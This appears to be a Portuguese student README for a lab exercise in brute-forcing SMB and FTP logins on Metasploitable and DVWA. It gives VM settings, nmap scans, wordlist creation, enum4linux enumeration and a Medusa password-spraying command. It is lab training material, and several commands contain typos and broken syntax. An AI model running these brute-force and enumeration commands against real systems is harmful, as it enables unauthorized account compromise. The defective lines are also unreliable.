# projeto-inicial-de-ataque-do-tipo-brute-force-
Repositorio voltado para a entrega do projeto de brute force utilizando o medusa e kali linux.
configuração das maquinas que serão utilizadas:
kali linux > sistemas:2048(memoria base), 2 processadores, armazenamento:25 GB e controladora sata.vdi, rede:placa em modo brigde
Metasploitable: sistemas:1024(memoria base),  1 processador, armazenamento:8 GB e controladora sata.vmdk,rede:placa em modo brigde
maquina utilizada para o teste de invação: kali linux 
maquina alvo para testar os comandos: Metasploitable e dvwa para invasão web
testes de conexão com o alvo: ftp + ip da maquina alvo
scan e varreduras de redes:
nmap -sV -p + numeração das portas
nmap -6 + ip da maquina
nmap -Pn -p + ip da maquina
criação de wordlists usando os comando a seguir:
echo -e " user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npasswprd\nqwerty\nmsfadmin" > pass.txt
escripsts:(criação de lista de usuarios)
echo -e " user\nmsfadmin\nservice" > smb_users.txt
cho -e " password\n123456\nwelcome\nmsfadmin' > senhas_spray.txt
enum4linux -a + ip da maquina | tee enum4_output.txt
medusa -h + ip da maquina - smb_user.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
teste para ver se estpa tendo acesso a maquina alvo:
enum4linux -a + ip da maquina | tee enum4_output.txt
smbclient -L //ip da maquina alvo -U nome de usuario(apos isso so colocar a senha obtida)
